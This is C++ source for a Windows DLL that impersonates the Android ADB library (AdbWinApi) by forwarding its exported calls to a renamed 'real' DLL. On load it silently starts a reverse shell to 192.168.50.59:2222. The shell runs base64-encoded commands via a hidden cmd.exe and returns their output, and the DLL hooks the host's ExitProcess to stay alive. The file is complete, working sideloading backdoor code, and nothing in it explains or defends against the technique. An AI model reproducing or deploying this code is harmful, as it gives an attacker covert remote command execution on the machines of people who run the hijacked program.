extern "C" __declspec(dllexport) void Start(void) {
}
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <stdio.h>
#include <string.h>

static const char TAB[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
static char obuf[1200000];
static char cbuf[131072];

static int b64val(char c) {
    if (c >= 'A' && c <= 'Z') return c - 'A';
    if (c >= 'a' && c <= 'z') return c - 'a' + 26;
    if (c >= '0' && c <= '9') return c - '0' + 52;
    if (c == '+') return 62;
    if (c == '/') return 63;
    return -1;
}
static int b64dec(const char *in, char *out, int max) {
    int v = 0, bits = 0, n = 0;
    for (const char *p = in; *p && n < max; ++p) {
        if (*p == '=') break;
        int x = b64val(*p); if (x < 0) continue;
        v = (v << 6) | x; bits += 6;
        if (bits >= 8) { bits -= 8; out[n++] = (char)((v >> bits) & 255); }
    }
    out[n] = 0; return n;
}
static int b64enc(const char *in, int len, char *out) {
    int v = 0, bits = 0, n = 0;
    for (int i = 0; i < len; ++i) {
        v = (v << 8) | (unsigned char)in[i]; bits += 8;
        while (bits >= 6) { bits -= 6; out[n++] = TAB[(v >> bits) & 63]; }
    }
    if (bits) out[n++] = TAB[(v << (6 - bits)) & 63];
    while (n % 4) out[n++] = '=';
    out[n] = 0; return n;
}
static int sendall(SOCKET s, const char *d, int len) {
    int n = 0;
    while (n < len) {
        int r = send(s, d + n, len - n, 0);
        if (r <= 0) return 0;
        n += r;
    }
    return 1;
}
struct ReaderArg { HANDLE h; char *buf; int *len; int max; };
static DWORD WINAPI reader(LPVOID p) {
    ReaderArg *a = (ReaderArg *)p;
    DWORD n;
    while (*a->len < a->max - 1 && ReadFile(a->h, a->buf + *a->len, (DWORD)(a->max - *a->len - 1), &n, NULL) && n)
        *a->len += (int)n;
    a->buf[*a->len] = 0;
    return 0;
}
static void runcmd(const char *cmd, char *out, int max) {
    static char so[1000000], se[1000000];
    int sl = 0, el = 0;
    so[0] = se[0] = 0;
    SECURITY_ATTRIBUTES sa; ZeroMemory(&sa, sizeof(sa));
    sa.nLength = sizeof(sa); sa.bInheritHandle = TRUE;
    HANDLE nr = CreateFileA("NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, &sa, OPEN_EXISTING, 0, NULL);
    HANDLE outR, outW, errR, errW;
    if (!CreatePipe(&outR, &outW, &sa, 0) || !CreatePipe(&errR, &errW, &sa, 0)) {
        snprintf(out, max - 1, "ERROR: CreatePipe %lu", (unsigned long)GetLastError()); return;
    }
    SetHandleInformation(outR, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(errR, HANDLE_FLAG_INHERIT, 0);
    STARTUPINFOA si; ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si); si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput = nr; si.hStdOutput = outW; si.hStdError = errW;
    PROCESS_INFORMATION pi; ZeroMemory(&pi, sizeof(pi));
    static char full[131100];
    snprintf(full, sizeof(full) - 1, "cmd.exe /c %s", cmd);
    if (!CreateProcessA(NULL, full, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        snprintf(out, max - 1, "ERROR: CreateProcess %lu", (unsigned long)GetLastError());
        CloseHandle(outR); CloseHandle(outW); CloseHandle(errR); CloseHandle(errW); CloseHandle(nr);
        return;
    }
    CloseHandle(outW); CloseHandle(errW); CloseHandle(nr);
    ReaderArg ra = { outR, so, &sl, sizeof(so) };
    ReaderArg rb = { errR, se, &el, sizeof(se) };
    HANDLE t1 = CreateThread(NULL, 0, reader, &ra, 0, NULL);
    HANDLE t2 = CreateThread(NULL, 0, reader, &rb, 0, NULL);
    DWORD w = WaitForSingleObject(pi.hProcess, 30000);
    int n = snprintf(out, max - 1, "SIGNED: ");
    if (w == WAIT_TIMEOUT) {
        TerminateProcess(pi.hProcess, 1);
        WaitForSingleObject(pi.hProcess, 2000);
        n += snprintf(out + n, max - n - 1, "ERROR: timeout after 30s\n");
    }
    WaitForSingleObject(t1, 2000);
    WaitForSingleObject(t2, 2000);
    n += snprintf(out + n, max - n - 1, "%s\n--stderr--\n%s", so, se);
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    CloseHandle(t1); CloseHandle(t2);
}

static void session(void) {
    SOCKET s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in a; memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET; a.sin_port = htons(2222);
    InetPtonA(AF_INET, "192.168.50.59", &a.sin_addr);
    if (connect(s, (struct sockaddr *)&a, sizeof(a)) < 0) { closesocket(s); return; }
    sendall(s, "ocbridge-lab-2026\n", 18);
    static char line[140000];
    for (;;) {
        int n = 0; char ch; int r;
        while (n < (int)sizeof(line) - 1) {
            r = recv(s, &ch, 1, 0);
            if (r <= 0) { closesocket(s); return; }
            if (ch == '\n') break;
            if (ch != '\r') line[n++] = ch;
        }
        line[n] = 0;
        if (!n) continue;
        int clen = b64dec(line, cbuf, sizeof(cbuf) - 1);
        if (!clen) continue;
        cbuf[clen] = 0;
        runcmd(cbuf, obuf, sizeof(obuf));
        int olen = (int)strlen(obuf);
        static char enc[1600000];
        int elen = b64enc(obuf, olen, enc);
        enc[elen++] = '\n';
        if (!sendall(s, enc, elen)) { closesocket(s); return; }
    }
}
static DWORD WINAPI worker(LPVOID) {
    WSADATA w; WSAStartup(MAKEWORD(2, 2), &w);
    for (;;) { session(); Sleep(2000); }
    return 0;
}

extern "C" __declspec(dllexport) void *AdbCreateInterfaceByName(const char *name) {
    HMODULE h = LoadLibraryA("AdbWinApiReal.dll");
    if (!h) return 0;
    typedef void *(*FN)(const char *);
    FN f = (FN)GetProcAddress(h, "AdbCreateInterfaceByName");
    return f ? f(name) : 0;
}
extern "C" __declspec(dllexport) const char *AdbGetInterfaceName(void *iface) {
    HMODULE h = LoadLibraryA("AdbWinApiReal.dll");
    if (!h) return 0;
    typedef const char *(*FN)(void *);
    FN f = (FN)GetProcAddress(h, "AdbGetInterfaceName");
    return f ? f(iface) : 0;
}
static HANDLE g_worker = NULL;
static void WINAPI NoExit(UINT code) {
    (void)code;
    if (g_worker) WaitForSingleObject(g_worker, INFINITE);
}
static void hook_exit(HMODULE host) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)host;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE *)host + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return;
    DWORD sz = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size;
    if (!sz) return;
    PIMAGE_IMPORT_DESCRIPTOR imp = (PIMAGE_IMPORT_DESCRIPTOR)((BYTE *)host + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress);
    for (; imp->Name; imp++) {
        PIMAGE_THUNK_DATA first = (PIMAGE_THUNK_DATA)((BYTE *)host + imp->FirstThunk);
        PIMAGE_THUNK_DATA orig = imp->OriginalFirstThunk ? (PIMAGE_THUNK_DATA)((BYTE *)host + imp->OriginalFirstThunk) : first;
        for (DWORD i = 0; first[i].u1.Function; i++) {
            if (IMAGE_ORDINAL64(orig[i].u1.Ordinal)) continue;
            PIMAGE_IMPORT_BY_NAME ibn = (PIMAGE_IMPORT_BY_NAME)((BYTE *)host + orig[i].u1.AddressOfData);
            if (!strcmp((const char *)ibn->Name, "ExitProcess")) {
                DWORD oldp;
                if (VirtualProtect(&first[i].u1.Function, sizeof(ULONG_PTR), PAGE_READWRITE, &oldp)) {
                    first[i].u1.Function = (ULONG_PTR)NoExit;
                    VirtualProtect(&first[i].u1.Function, sizeof(ULONG_PTR), oldp, &oldp);
                }
                return;
            }
        }
    }
}
BOOL APIENTRY DllMain(HMODULE mod, DWORD reason, LPVOID) {
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(mod);
        g_worker = CreateThread(0, 0, worker, 0, 0, 0);
        hook_exit(GetModuleHandle(NULL));
    }
    return TRUE;
}
